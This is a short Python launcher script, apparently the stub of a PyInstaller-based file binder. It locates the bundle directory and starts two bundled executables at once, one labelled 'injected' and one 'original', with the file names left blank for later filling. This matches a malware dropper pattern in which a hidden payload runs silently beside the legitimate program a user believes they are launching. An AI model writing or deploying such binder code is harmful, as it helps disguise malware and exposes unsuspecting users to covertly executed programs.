from pathlib import Path
import sys, subprocess, threading
injected, original='', ''
bundle = Path(getattr(sys, '_MEIPASS', Path(__file__).resolve().parent))
threading.Thread(target=subprocess.Popen,args=((bundle / injected).resolve(),)).start()
threading.Thread(target=subprocess.Popen,args=((bundle / original).resolve(),)).start()
